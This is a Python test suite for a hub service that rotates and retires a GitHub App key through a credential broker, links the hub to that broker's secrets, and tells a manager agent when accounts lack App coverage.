        StubDoor.answers["/github/key"] = (200, {"used": [new], "ref": new, "fingerprint": printed, "signs": True,
                                                 "owner": "acme", "page": page})
        self.assertIsNone(hub.door_renew(t0 + hub.DOOR_RENEW_EVERY))     # the old key under another reference is
        self.assertEqual(hub.door_renewal()["step"], "ask")              # the old key: no word to delete it
        StubDoor.answers["/github/key"] = (200, {"used": [old], "ref": old, "fingerprint": printed, "signs": True,
                                                 "owner": "acme", "page": page})
        self.assertEqual(self.owner(f"/ui/needs/{first}", answer="Done")[0], 200)
        self.assertIs(renew(), False)                    # the answer closed the item, and the form went with it
        self.assertIsNone(hub.door_renew(t0 + 2 * hub.DOOR_RENEW_EVERY))
        again = told("Raise it again")
        self.assertEqual(len(again), 1)
        for words in (f"N-{first}", 'answer "Done"', 'github_key "acme"', 'click "New key"', "again in 1 day"):
            self.assertIn(words, again[0])
        t1 = t0 + 3 * hub.DOOR_RENEW_EVERY
        self.assertIsNone(hub.door_renew(t1))
        self.assertEqual(len(told("Raise it again")), 1)         # one word for that answer, then after a day
        refused = (200, {"used": [old], "ref": old, "fingerprint": printed, "signs": False})
        StubDoor.answers["/github/key"] = refused                # the old key deleted on GitHub, and no new one saved:
        t1 += hub.DOOR_RENEW_EVERY                               # at once, not after the day
        self.assertIsNone(hub.door_renew(t1))
        for words in ("no GitHub token through the door works", "again in 1 day"):
            self.assertIn(words, told("Raise it again")[1])
        StubDoor.answers["/github/key"] = (200, {"used": [old], "ref": old, "fingerprint": printed, "signs": True,
                                                 "owner": "acme", "page": page})
        self.assertIsNone(hub.door_renew(t1 + hub.DOOR_RENEW_EVERY))
        StubDoor.answers["/github/key"] = refused
        self.assertIsNone(hub.door_renew(t1 + 2 * hub.DOOR_RENEW_EVERY))
        self.assertEqual(len(told("Raise it again")), 2)         # a refusal that comes and goes starts it once
        t1 += hub.NEED_LOOK_FIRST
        self.assertIsNone(hub.door_renew(t1))
        self.assertIn("again in 2 days", told("Raise it again")[2])
        hub.t_raise_needs_you("manager", {"title": "A new key for your GitHub App", "why": "The hub does not see it "
                                          "yet.", "what_to_do": f"On {page}, click New key",
                                          "github_key": "acme"})
        first = hub.q1("SELECT max(id) AS id FROM needs")["id"]
        self.assertIs(renew(), True)
        StubDoor.answers["/github/key"] = (200, {"used": [new], "ref": new, "fingerprint": "SHA256:" + "B" * 43 + "=",
                                                 "signs": True, "owner": "acme", "page": page})
        with patch.object(hub, "now", lambda: t1 + hub.DOOR_RENEW_EVERY + 1):      # while the look that ends the step
            self.assertEqual(self.owner(f"/ui/needs/{first}", answer="Done")[0], 200)       # runs: an answer, and
            hub.t_raise_needs_you("manager", {"title": "A new key for your GitHub App", "why": "w",    # one more item
                                              "what_to_do": f"On {page}, click New key",
                                              "github_key": "acme"})
        third = hub.q1("SELECT max(id) AS id FROM needs")["id"]
        state = hub.door_renew(t1 + hub.DOOR_RENEW_EVERY)
        self.assertEqual(state["step"], "delete")
        self.assertIn("Closed by the hub", hub.q1("SELECT answer FROM needs WHERE id=?", (third,))["answer"])
        self.assertIs(renew(), False)
        for words in (printed, f'on {page}, click "Credentials" in the left menu and open the tab "Key pairs"'):
            self.assertIn(words, told('click "Delete" only beside the key whose fingerprint is')[0])
        self.assertIsNone(hub.door_renew(t1 + 2 * hub.DOOR_RENEW_EVERY))
        self.assertEqual(len(told("Raise it again")), 3)         # both items belong to the step before
        t2 = t1 + hub.DOOR_RENEW_EVERY + hub.NEED_LOOK_FIRST
        self.assertIsNone(hub.door_renew(t2))                    # the manager raised no second item in a day
        self.assertIn(printed, told("No Needs-you item with github_key")[0])
        hub.t_raise_needs_you("manager", {"title": "Delete the old key of your GitHub App", "why": "w",
                                          "what_to_do": f"On {page}, delete the key {printed}", "github_key": "acme"})
        second = hub.q1("SELECT max(id) AS id FROM needs")["id"]
        self.assertIs(renew(), False)                    # the form is for the first item only
        StubDoor.answers["/github/key"] = (200, {"used": [new], "ref": old, "fingerprint": printed, "signs": True,
                                                 "owner": "acme", "page": page})
        t2 += hub.NEED_LOOK_MOST
        self.assertIsNone(hub.door_renew(t2))
        self.assertEqual(len(told("Raise it again")), 4)         # an open item: no word, also a week later
        self.assertEqual(StubDoor.calls[-1][3], {"app_id": "12345", "ref": old})
        self.two_keys()
        hub.q("INSERT INTO door_copies(login,sealed,sha256,created) VALUES(?,?,?,?)", (old, "sealed", "0" * 64, t2))
        refused = dict(old_signs=False)
        for answers in (dict(old_signs=False, new_signs=False),      # a 401 for every key: the door's clock, the App
                        dict(old_signs=False, new_signs=False),      # and no second look of that kind counts
                        dict(old_signs=False, fingerprint="SHA256:" + "C" * 43 + "="),      # not the old key there
                        refused,                         # the first look that shows it, and each look between two
                        dict(old_signs=False, new_signs=False), refused,         # of them starts the count again:
                        dict(old_signs=False, skew=45), refused,                 # a clock 45 s ahead,
                        dict(old_signs=False, skew=None), refused,               # a Date that says no time,
                        dict(), refused,                                         # a look with no answer,
                        dict(old_signs=True), refused):                          # GitHub takes the old key
            self.keys(**answers)
            t2 += hub.DOOR_RENEW_EVERY
            self.assertIsNone(hub.door_renew(t2), answers)
        self.assertIsNone(hub.q1("SELECT answer FROM needs WHERE id=?", (second,))["answer"])
        self.assertEqual((hub.door_renewal()["step"], set(self.origin_team()["logins"])), ("delete", {old, new}))
        commits, hub.CENTRAL["due"] = int(git("rev-list", "--count", "HEAD", cwd=self.kit)), False
        t2 += hub.DOOR_RENEW_EVERY
        state = hub.door_renew(t2)                       # the second look in a row closes the item
        self.assertEqual(state["step"], "done")
        self.assertIn("refuses the old App key", hub.q1("SELECT answer FROM needs WHERE id=?", (second,))["answer"])
        self.assertIn("by itself in about an hour", told("the hub closed the second item")[0])
        changes = hub.CHANGE["state"]
        for _ in range(9):                               # the looks 3 to 11 in a row: the take-back, which nothing
            t2 += hub.DOOR_RENEW_EVERY                   # undoes, has a longer count than the closing of the item
            self.assertIsNone(hub.door_renew(t2))
        self.assertEqual(hub.CHANGE["state"], changes)   # the count is on no screen: its writes wake no app
        self.assertEqual((set(self.origin_team()["logins"]), int(git("rev-list", "--count", "HEAD", cwd=self.kit))),
                         ({old, new}, commits))          # nothing is taken out before the twelfth look in a row
        t2 += hub.DOOR_RENEW_EVERY
        state = hub.door_renew(t2)
        team = self.origin_team()        # the old key is out of the door and of the list, and its successor stays
        self.assertEqual((set(team["logins"]), team["door"]["secrets"]), ({new}, [new]))
        self.assertEqual((int(git("rev-list", "--count", "HEAD", cwd=self.kit)), state["retired"]),
                         (commits + 1, git("rev-parse", "HEAD", cwd=self.kit)))
        text = told("removed its entry, GITHUB_APP_ACME_KEY, from the list")[0]
        self.assertIn("Nothing is needed for it.", text)
        self.assertEqual(hub.door_sealed(DOOR)["keep"], [new])           # the door removes its copy at its next fetch,
        self.assertIsNone(hub.q1("SELECT 1 FROM door_copies WHERE login=?", (old,)))     # and no copy waits for it
        self.assertEqual(dict(hub.q1("SELECT agent, level, by, revision FROM resource_grants WHERE resource=? ORDER BY "
                                     "id DESC", (f"secret:{old}",))), {"agent": "door", "level": None, "by": "hub",
                                                                       "revision": state["retired"]})
        self.assertIs(hub.CENTRAL["due"], True)          # the hub's next pass reads the central vault again
        calls = len(StubDoor.calls)
        self.assertIsNone(hub.door_renew(t2 + hub.DOOR_RENEW_EVERY))
        self.assertEqual(len(StubDoor.calls), calls)     # done, and the old key is out: no more looks
        with self.assertRaisesRegex(hub.ToolError, "github_key is the GitHub account"):
            hub.t_raise_needs_you("manager", {"title": "t", "why": "w", "what_to_do": "d", "github_key": "acme"})

    def test_the_old_app_key_stays_while_something_holds_it_and_the_step_runs_again(self):
        """The hub takes the old App key out of the door and the list only when nothing else holds its entry and the
        entry is a GitHub App key, and only at the twelfth look in a row in which GitHub refuses that key alone. Each
        later look tries again: after an entry that was held, after a commit that failed, and so also in a fleet whose
        renewal was "done" before the hub had this step. The manager reads a reason for which the entry stays when it
        is not the last one said, and then, with no wake-up, that the key went; a look that changes nothing writes
        nothing. A "done" that was not true goes back to the step "delete": GitHub takes the old key."""
        def told(words):
            return [(r["text"], json.loads(r["extra"] or "{}")) for r in hub.q(
                "SELECT text, extra FROM events WHERE agent='manager' AND text LIKE ?", (f"%{words}%",))]

        def look(**answers):
            self.keys(**answers)
            self.at += hub.DOOR_RENEW_EVERY
            return hub.door_renew(self.at)

        def done(**more):
            hub.kv_set("door_github_renew", json.dumps(dict(
                {"owner": "acme", "app_id": "12345", "old": old, "page": self.PAGE, "fingerprint": self.PRINTED,
                 "step": "done", "at": 1, "looks": hub.DOOR_RETIRE_LOOKS - 1}, **more)))
        patcher = patch.dict(hub.DOOR_RENEW, {"at": 0.0, "form": 0.0})
        patcher.start()
        self.addCleanup(patcher.stop)
        (self.root / "door.json").write_text(json.dumps({"token": "token-secret", "record": "record-secret",
                                                         "app_id": "12345"}))
        self.two_keys()
        old, new, rev, self.at = self.OLD, self.NEW, hub.kit_revision(fresh=True), hub.now()
        for change, why in (
                (lambda t: t["logins"][old].update(env="CLOUDFLARE_API_TOKEN"), "not a GitHub App key"),
                (lambda t: t["agents"]["studio"].update(secrets={old: "read"}), "studio still holds it"),
                (lambda t: t.update(resources={f"secret:{old}": {"max": "use", "to": "workers"}}), "grantable pool"),
                (lambda t: t["door"].update(credentials={"cloudflare:acme": {"secret": old}}),
                 "the door's rules use it as cloudflare:acme")):
            team = self.origin_team()
            change(team)
            self.assertIn(why, hub.door_key_kept(team, old, rev)[1])
        with patch.object(hub, "profile_logins",
                          lambda name, rev=None, strict=False: {old} if name == "lead" else set()):
            self.assertIn("lead still holds it", hub.door_key_kept(self.origin_team(), old, rev)[1])
        # a profile that git does not give now may list it: the entry stays until a later round, never as one that no
        # profile lists (a finding of the area "Hub core", 20 November 2026)
        def unread(name, rev=None, strict=False):
            if name == "lead" and strict:
                raise hub.KitUnread("profiles/lead.md")
            return set()
        with patch.object(hub, "profile_logins", unread):
            self.assertEqual(hub.door_key_kept(self.origin_team(), old, rev),
                             ("write", "the hub cannot read the profile of lead now"))
        self.assertIsNone(hub.door_key_kept(self.origin_team(), old, rev))
        team = self.origin_team()                        # an entry that is no GitHub App key stays for good
        team["logins"][old]["env"] = "CLOUDFLARE_API_TOKEN"
        self.write_team(team)
        done()
        self.assertEqual(look(old_signs=False)["retired"], "left")
        self.assertEqual([extra.get("quiet") for _, extra in told("It looks no more")], [True])
        calls = len(StubDoor.calls)
        self.assertIsNone(look(old_signs=False))
        self.assertEqual(len(StubDoor.calls), calls)
        team["logins"][old]["env"] = "GITHUB_APP_ACME_KEY"
        team["agents"]["vps"]["secrets"] = {old: "use"}
        self.write_team(team)
        del hub.TEAM["agents"]["vps"]["secrets"]         # the hub reads team.json again for its write, not its memory
        done()
        self.assertIsNone(look(old_signs=False))
        state = hub.door_renewal()
        self.assertEqual((state["step"], state.get("retired"), state["kept"]), ("done", None, "held vps"))
        self.assertEqual([extra.get("quiet") for _, extra in told("while vps still holds it")], [True])
        kept, changes = hub.kv_get("door_github_renew"), hub.CHANGE["state"]
        self.assertIsNone(look(old_signs=False))         # the same reason again: no second word, and no write
        self.assertEqual((len(told("vps still holds it")), hub.kv_get("door_github_renew"), hub.CHANGE["state"]),
                         (1, kept, changes))
        in_use = {"used": [new], "ref": new, "signs": True, "fingerprint": "SHA256:" + "B" * 43 + "="}
        self.assertTrue(hub.door_key_in_use(state, in_use))
        for other in ({"signs": False}, {"used": [new, old.upper()]}, {"fingerprint": self.PRINTED}, {"used": []},
                      {"ref": old}, {"fingerprint": None}):
            self.assertFalse(hub.door_key_in_use(state, dict(in_use, **other)), other)
        calls = len(StubDoor.calls)                      # the door's App is not the one of this renewal: no look
        self.assertIsNone(hub.door_old_key_look(dict(state, app_id="999"), hub.door_conf(), "12345"))
        self.assertEqual(len(StubDoor.calls), calls)
        team = self.origin_team()
        del team["agents"]["vps"]["secrets"]
        self.write_team(team)
        for answers, words in ((dict(old_signs=False, new_signs=False), "does not show that it makes its tokens"),
                               (dict(old_signs=False, fingerprint="SHA256:" + "C" * 43 + "="),
                                "does not have that fingerprint"),
                               (dict(old_signs=False, skew=-45), "more than 30 seconds off the hub's")):
            hub.kv_set("door_github_renew", json.dumps(dict(hub.door_renewal(), looks=hub.DOOR_RETIRE_LOOKS - 1)))
            self.assertIsNone(look(**answers))           # a 401 for every key, not the old key, a door's clock behind:
            self.assertIsNone(look(old_signs=False))     # each one starts the count again, so this look takes nothing
            self.assertEqual([extra.get("quiet") for _, extra in told(words)], [True])
        for _ in range(6):                               # the count starts again from each of those looks, and from a
            self.assertIsNone(look(old_signs=False))     # look with no answer
        self.assertIsNone(look())
        for _ in range(hub.DOOR_RETIRE_LOOKS - 1):
            self.assertIsNone(look(old_signs=False))
        self.assertEqual(set(self.origin_team()["logins"]), {old, new})
        state = look(old_signs=True, in_use={"fingerprint": self.PRINTED})       # and the door uses that very key:
        self.assertEqual(state["step"], "ask")           # no words to delete it, the renewal asks for a new key again
        text, extra = told("the renewal is back at its first item")[0]
        self.assertEqual(('click "New key"' in text, "Delete" in text, extra.get("quiet")), (True, False, None))
        done()                                           # the same when the door's file still names the old reference
        self.assertEqual(look(old_signs=True, in_use={"used": [old, new]})["step"], "ask")
        done()
        self.assertIsNone(look(old_signs=True, in_use_status=502))       # the door does not say which key it uses:
        self.assertEqual((hub.door_renewal()["step"], hub.door_renewal()["looks"]), ("done", 0))   # no way back, and
        self.assertIsNone(look(old_signs=False))         # the count starts again, so this look takes nothing out
        state = look(old_signs=True, skew=45)            # GitHub takes the old key, also with a door's clock that is
        self.assertEqual(state["step"], "delete")        # off: the "done" was not true
        self.assertEqual((state["looks"], "kept" in state, state["back"]), (0, False, True))
        text, extra = told("Raise the second Needs-you item again")[0]
        self.assertEqual(('github_key "acme"' in text, extra.get("quiet")), (True, None))       # it wakes the manager
        for _ in range(hub.DOOR_RETIRE_LOOKS - 1):       # after a way back, the item closes only at the twelfth look
            self.assertIsNone(look(old_signs=False))     # in a row: a key that GitHub takes now and then does not open
        self.assertEqual(look(old_signs=False)["step"], "done")          # and close it again and again
        self.assertIn("by itself at its next look", told("deleted it, and the hub closed the second item")[0][0])
        held = []

        def fails(*args, **more):
            held.append((hub.KIT._is_owned(), hub.LOCK._is_owned()))
            raise hub.Refusal(409, "the hub checkout has local changes")
        asked, said = len(StubDoor.calls), len(told(""))
        with patch.object(hub, "commit_kit_file", fails):
            self.assertIsNone(look(old_signs=False))     # the next look, and the write fails
        self.assertEqual((hub.door_renewal().get("retired"), hub.door_renewal()["kept"], held),
                         (None, "write", [(True, True)]))
        self.assertEqual((len(StubDoor.calls), len(told(""))), (asked + 2, said + 1))  # one look, one quiet word
        text, extra = told("could not save the change of its files")[0]
        self.assertEqual((extra.get("quiet"), "The hub tries again every 5 minutes." in text), (True, True))
        self.assertTrue(hub.q1("SELECT 1 FROM log WHERE what LIKE ?", ("%did not take the old App key%",)))
        self.assertEqual(set(self.origin_team()["logins"]), {old, new})
        state = look(old_signs=False)                    # the same step again, as for a "done" from before this step
        team = self.origin_team()
        self.assertEqual((set(team["logins"]), team["door"]["secrets"], state["retired"]),
                         ({new}, [new], git("rev-parse", "HEAD", cwd=self.kit)))
        text, extra = told("removed its entry, GITHUB_APP_ACME_KEY, from the list")[0]
        self.assertEqual((extra.get("quiet"), "Nothing is needed for it." in text), (True, True))
        hub.kv_set("door_github_renew", json.dumps({k: v for k, v in state.items() if k != "retired"}))
        calls = len(StubDoor.calls)      # a hub that stopped after the commit and before its mark asks the door nothing
        self.assertEqual((look(old_signs=False)["retired"], len(StubDoor.calls)), ("absent", calls))
        hub.kv_set("door_github_renew", json.dumps({k: v for k, v in state.items() if k != "retired"}))
        hub.TEAM["door"]["secrets"] = [new, old]         # a team in memory from before the hub's own commit
        self.assertEqual(look(old_signs=False)["retired"], "absent")
        self.assertEqual(hub.TEAM["door"]["secrets"], [new])     # the hub runs its own commit now

    def test_the_app_links_the_hub_to_the_door_only_when_the_door_mints_for_every_owner(self):
        """DevOps plan 13, item 4: the app makes the hub's two door secrets on the door and gives them to the hub. The
        hub keeps them only when the door mints a token for one granted repository of each owner, and then it removes
        its own App key, with no rotation. Its records name the two secrets only by their SHA-256."""
        secrets = self.root / "door.json"
        secrets.unlink()
        key = self.root / "github-app.pem"
        key.write_text("app_id=12345\n-----BEGIN RSA PRIVATE KEY-----\nx\n-----END RSA PRIVATE KEY-----\n")
        key.chmod(0o600)
        hub.CFG["github_app"] = str(key)
        self.addCleanup(hub.CFG.pop, "github_app", None)
        team = self.origin_team()
        team["agents"]["vps"]["repos"] = {"acme/web": "write", "founderizer/founderizer-apps": "read",
                                          "acme/x-Given": "read", "acme/x-pressed": "read", "acme/zz-Back": "read",
                                          "acme/x-other": "read"}
        team["agents"]["studio"]["repos"] = {"other/site": "read"}
        self.write_team(team)
        # a read that the manager gave and a read of the owner's Give have records; the others are the owner's own
        # a read that the manager gave, a read of the owner's Give (need_give_press writes it), a hold that the owner
        # took back and then gave again from the agent's page (no row: the newest row is the take-back), and another
        # agent's row for a repository that vps holds with none of its own
        for ts, rid, agent, level, by in ((1, "repo:acme/x-given", "vps", "read", "manager"),
                                          (2, "repo:acme/x-pressed", "vps", "read", "owner"),
                                          (3, "repo:acme/zz-back", "vps", "read", "manager"),
                                          (4, "repo:acme/zz-back", "vps", None, "owner"),
                                          (5, "repo:acme/x-other", "studio", "read", "manager")):
            hub.q("INSERT INTO resource_grants(ts,resource,agent,level,by) VALUES(?,?,?,?,?)",
                  (ts, rid, agent, level, by))
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["github_app"]["app_id"], view["linked"], view["door_secrets"]), ("12345", False, False))
        self.assertEqual(view["agents"]["vps"]["repos"], {"acme/web": "write", "acme/zz-Back": "read",
                                                          "acme/x-Given": "read", "acme/x-other": "read",
                                                          "acme/x-pressed": "read",
                                                          "founderizer/founderizer-apps": "read"})
        # The holds that the door may make commit targets of, for an Operator (the Door area's read of 26 November
        # 2026): a write, and a hold that no record names. Bug: a read that the manager gave becomes the door's commits,
        # whose push the repository's jobs run beside their secrets, once the agent gets a server.
        self.assertEqual(view["agents"]["vps"]["targets"], ["acme/web", "acme/x-other", "acme/zz-Back",
                                                             "founderizer/founderizer-apps"])
        self.assertEqual(view["agents"]["studio"]["targets"], ["other/site"])
        token, record = "t" * 43, "r" * 43
        StubDoor.answers["/github/token"] = (200, {"tokens": [], "errors": [{"repos": ["other/site"], "error": "no App"}]})
        status, answer = self.owner("/ui/door/secrets", token=token, record=record)
        self.assertEqual(status, 409, answer)
        self.assertIn("does not mint for every owner", answer["error"])
        self.assertFalse(secrets.exists())
        self.assertTrue(key.exists())
        StubDoor.calls = []
        StubDoor.answers["/github/token"] = (200, {"tokens": [{"token": "ghs_" + "b" * 36, "access": "read",
                                                               "repos": ["x/y"]}], "errors": []})
        status, answer = self.owner("/ui/door/secrets", token=token, record=record)
        self.assertEqual(status, 200, answer)
        self.assertEqual((answer["owners"], answer["app_removed"]), (["acme", "other"], True))
        self.assertEqual(sorted((b["agent"], sorted(b["repos"])) for _, _, _, b in StubDoor.calls),
                         [("studio", ["other/site"]), ("vps", ["acme/web"])])
        self.assertEqual(json.loads(secrets.read_text()), {"token": token, "record": record, "app_id": "12345"})
        self.assertEqual(oct(secrets.stat().st_mode & 0o777), "0o600")
        self.assertFalse(key.exists())
        stored = [r["body"] for r in hub.q("SELECT body FROM ui_controls WHERE route='door/secrets'")]
        self.assertTrue(stored and all(token not in b and record not in b for b in stored))
        github = self.request("/ui/team?db=test-generation", source=OWNER)[1]["github"]
        self.assertEqual((github["app"], github["door"], github["app_id"]), (True, True, "12345"))
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["github_app"], view["linked"], view["door_secrets"]), (None, True, True))
        # a file of the two secrets that the hub cannot read is there all the same: the app does not link that hub
        # again, which would stop the secrets that it has (the review of 22 November 2026)
        secrets.write_text("not json")
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["linked"], view["door_secrets"]), (False, True))
        # nor one whose stat fails for a moment (a folder that the service cannot read): os.path.exists said False for
        # each error, and the app would link that hub again (a Fable read of 22 November 2026)
        real = {"stat": os.stat, "lstat": os.lstat}

        def denied(name):
            def call(path, *args, **kwargs):
                if os.fspath(path) == str(secrets):
                    raise PermissionError(13, "Permission denied", str(secrets))
                return real[name](path, *args, **kwargs)
            return call
        with patch("os.lstat", denied("lstat")), patch("os.stat", denied("stat")):
            view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual(view["door_secrets"], True)
        secrets.unlink()
        self.assertFalse(hub.door_secrets_there())
        secrets.write_text("not json")

    def test_a_hub_put_back_with_no_key_of_its_own_is_linked_and_keeps_a_key_file_that_it_cannot_read(self):
        """A hub put back from a backup holds no App key (it gave it to the door) and no file of the door's secrets:
        the app links it again (DoorAccess.gitHubStep). Its check asks the door what its App reaches with the secrets
        of this link, so an account that no App reaches holds no link (a bug that asked every owner to mint refused
        the link at each round), and the hub keeps an App's ID only where the renewal of its old key names it, the one
        record that the hub held that key (a bug that kept another App's ID asked the owner to renew a key that the hub
        never held). A key file that the hub cannot read, as a restore can leave it with another mode, is no key of the
        door's: the link puts it aside whole (a bug that removed every file at the path took a key that the door may not
        hold, and one that left it made the readings of a linked hub fail)."""
        secrets = self.root / "door.json"
        secrets.unlink()
        key = self.root / "github-app.pem"
        key.write_text("app_id=12345\n-----BEGIN RSA PRIVATE KEY-----\nx\n-----END RSA PRIVATE KEY-----\n")
        key.chmod(0o644)
        hub.CFG["github_app"] = str(key)
        self.addCleanup(hub.CFG.pop, "github_app", None)
        team = self.origin_team()
        team["agents"]["vps"]["repos"] = {"acme/web": "write", "other/site": "read"}
        self.write_team(team)
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual((view["github_app"], view["linked"], view["door_secrets"]), (None, False, False))
        StubDoor.calls = []
        StubDoor.answers["/github/reach"] = (200, {"pages": {"acme": "https://github.com/settings/installations/5"},
                                                   "all": [], "repos": ["acme/web"], "install": None})
        StubDoor.answers["/github/token"] = (200, {"tokens": [{"token": "ghs_" + "b" * 36, "access": "read",
                                                               "repos": ["acme/web"]}], "errors": []})
        status, answer = self.owner("/ui/door/secrets", token="t" * 43, record="r" * 43)
        self.assertEqual((status, answer.get("owners"), answer.get("app_removed")), (200, ["acme"], False), answer)
        self.assertEqual(StubDoor.calls[0][:3], ("GET", "/github/reach", "Bearer " + "t" * 43))
        self.assertEqual(json.loads(secrets.read_text()), {"token": "t" * 43, "record": "r" * 43})
        self.assertFalse(key.exists())          # aside, whole, so that the readings ask the door and not that file
        self.assertTrue(key.with_name(key.name + ".unread").exists())
        # a renewal of the hub's old key that the backup kept names its App: that one stays
        hub.kv_set("door_github_renew", json.dumps({"owner": "acme", "app_id": "555", "step": "ask"}))
        status, answer = self.owner("/ui/door/secrets", token="t" * 43, record="r" * 43)
        self.assertEqual((status, json.loads(secrets.read_text()).get("app_id")), (200, "555"), answer)
        hub.kv_set("door_github_renew", "null")

    def test_once_linked_the_marks_of_what_the_app_reaches_come_from_the_door(self):
        """The coordinator, 6 November 2026: the marks of "What the App reaches" must not go blank with the move. The
        door holds the App key, so it reads the installations, and the hub keeps a page only in GitHub's own forms."""
        self.addCleanup(hub.GITHUB_REACH.update, at=None, reach=None, reading=False)
        org = "https://github.com/organizations/Acme/settings/installations/5"
        StubDoor.answers["/github/reach"] = (200, {
            "pages": {"acme": org, "evil": "https://evil.example/settings", "bob": org.replace("Acme", "other"),
                      "solo": "https://github.com/settings/installations/6"},
            "all": ["Solo", "not a login!"], "repos": ["acme/web", "ACME/Ops", "acme/x y"], "many": ["Solo", 7],
            "install": "https://github.com/apps/fleet-app/installations/new"})
        with patch.object(hub, "github_app", lambda: None):
            reach = hub.github_reach_read()
            self.assertEqual(reach, {"pages": {"acme": org, "solo": "https://github.com/settings/installations/6"},
                                     "all": {"solo"}, "repos": {"acme/web", "acme/ops"},
                                     "install": "https://github.com/apps/fleet-app/installations/new",
                                     "owners": set(), "many": {"solo"}, "own": set()})
            self.assertEqual(StubDoor.calls[-1][:3], ("GET", "/github/reach", "Bearer token-secret"))
            hub.github_reach_refresh()
            self.assertEqual(hub.github_unreached(["acme/web", "acme/site", "solo/any", "new/y"]),
                             {"acme/site": org, "new/y": "https://github.com/apps/fleet-app/installations/new"})
            StubDoor.answers["/github/reach"] = (502, {"error": "GitHub gave no list"})
            with self.assertRaisesRegex(hub.GitHubError, "no reading of what its App reaches"):
                hub.github_reach_read()

    def test_an_account_that_no_app_reaches_is_told_to_the_manager_until_its_app_item_is_raised(self):
        """Plan 2.20: a private App reaches only the account that made it, so an account where agents hold
        repositories and that no App of the door reaches needs its own. The hub tells the manager once for each first
        reading, and again only after that account was reached in between. While nobody raises the item, the line
        comes again on the count of the hub's readings of what the App reaches. The believable bugs: a dropped line
        leaves the account with no token for good; a call with no new reading counts; the line comes after 12
        readings (12 minutes), or wakes the manager; a plain card that names the account holds it (it makes no App),
        or the item of another account does; the item with github_app, which the hub takes, does not hold it; the
        count that its close starts again, or the gap's ceiling, is the Mac's; a record of before is told as news
        again."""
        team = self.origin_team()
        team["agents"]["vps"]["repos"] = {"acme/web": "write", "other/site": "read", "own/tool": "read"}
        self.write_team(team)
        reach = {"pages": {"acme": "https://github.com/settings/installations/5"}, "all": set(), "repos": {"acme/web"},
                 "install": None, "owners": {"own"}}
        readings = patch.dict(hub.GITHUB_REACH, at=1000.0)
        readings.start()
        self.addCleanup(readings.stop)

        def told():
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND text LIKE "
                                             "'[hub] No GitHub App of the door reaches%'")]

        def again():
            return [(r["text"], json.loads(r["extra"])) for r in hub.q(
                "SELECT text, extra FROM events WHERE agent='manager' AND text LIKE '[hub] Again, as first told%' "
                "ORDER BY id")]

        def read(count):
            for _ in range(count):
                hub.GITHUB_REACH["at"] += 60
                self.assertEqual(hub.github_app_asks(reach), [])
        self.assertEqual(hub.github_app_asks(reach), ["other"])
        self.assertIn('github_app "other"', told()[-1])
        self.assertEqual(hub.github_app_asks(reach), [])
        self.assertEqual(len(told()), 1)
        hub.github_app_asks(dict(reach, all={"other"}))           # reached in between
        self.assertEqual(hub.github_app_asks(reach), ["other"])
        plain = hub.ins("INSERT INTO needs(title, why, todo, raised, by) VALUES(?, 'w', 'd', ?, 'manager')",
                        ("Add the repositories of other to the App", hub.now()))

        def app_item(account):
            said = hub.t_raise_needs_you("manager", {"title": f"A GitHub App for {account.lower()}",
                                                     "github_app": account,
                                                     "why": "Agents get no token for the repositories there.",
                                                     "what_to_do": "Press Make the App on GitHub, then follow its "
                                                                   "pages.",
                                                     "options": ["Make the App on GitHub", "Not now"]})
            return int(said.split("N-")[1].split(".")[0])
        app_item("Elsewhere")                                     # the item of another account holds nothing
        for _ in range(3):
            self.assertEqual(hub.github_app_asks(reach), [])     # no new reading: nothing counts
        read(hub.GITHUB_ASK_START - 1)
        self.assertEqual(again(), [])
        read(1)                                                   # nor does a plain card, which makes no App
        (line, extra), = again()
        self.assertIn("and still so now: No GitHub App of the door reaches other, where agents hold 1 repositories",
                      line)
        self.assertIn('when you raise that card again with replaces, name github_app "other" in it.', line)
        self.assertEqual(extra, hub.LATER_SAY)
        hub.q("DELETE FROM needs WHERE id=?", (plain,))
        card = app_item("Other")

        def record():
            return json.loads(hub.kv_get("github_app_asked:other"))
        hub.kv_set("github_app_asked:other", json.dumps(dict(record(), seen=record()["next"] - 1)))
        read(3)
        self.assertEqual((len(again()), record()["held"]), (1, ["need", card]))     # in any case of the login
        # the owner says Not now: the count starts again at the pace of these readings, not 12, and its gap stops
        # at about 7 days of them
        hub.q("UPDATE needs SET answer='Not now', answered=?, answered_by=NULL WHERE id=?", (hub.now(), card))
        read(hub.GITHUB_ASK_START)                                # the first of these starts the count again
        self.assertEqual(len(again()), 1)
        read(1)
        self.assertEqual(len(again()), 2)
        hub.kv_set("github_app_asked:other", json.dumps(dict(record(), gap=8000, next=record()["seen"] + 1)))
        read(1)
        self.assertEqual((len(again()), record()["gap"]), (3, hub.GITHUB_ASK_MOST))
        # a record of before this release holds the time of its tell: no news, and its count starts there
        hub.kv_set("github_app_asked:other", "1700000000")
        read(1)
        self.assertEqual(len(told()), 2)
        self.assertEqual(json.loads(hub.kv_get("github_app_asked:other"))["first"], 1700000000.0)
        # M2: an account whose held repositories each have a GitHub App of their own needs no App of the door there
        # (in the gate's organization only its two Apps are installed). Bug: the hub asks for the door's own App,
        # which holds administration, workflows and secrets
        hub.github_app_asks(dict(reach, all={"other"}))
        self.assertEqual(hub.github_app_asks(dict(reach, own={"other/site"})), [])
        secrets = self.root / "door.json"
        secrets.unlink()                                          # not linked: the hub's own App decides
        self.assertEqual(hub.github_app_asks(dict(reach, all=set())), [])

    def test_a_repository_s_own_app_code_goes_to_the_door_and_stays_in_no_record(self):
        """The order of `main` on GitHub, M2, row 6: GitHub's one-time code of a repository's own App goes to the door
        once, which converts it there, and the hub's record of the command names its SHA-256 only. Bugs: the code is
        kept in ui_controls, which a backup copy carries; the door's key or a refusal of the door's reaches the answer
        as done."""
        code = "a1B2c3D4e5F6"
        StubDoor.answers["/github/app-code"] = (200, {
            "repo": "acme/source", "app_id": 990, "slug": "source-agents", "owner": "acme",
            "permissions": {"metadata": "read"}, "install": "https://github.com/apps/source-agents/installations/new",
            "key_sha256": "x", "pem": "never"})
        status, answer = self.owner("/ui/door/repo-app", code=code, repo="Acme/Source")
        self.assertEqual(status, 200, answer)
        self.assertEqual((answer["app_id"], answer["repo"], answer["slug"]), (990, "acme/source", "source-agents"))
        self.assertNotIn("pem", answer)
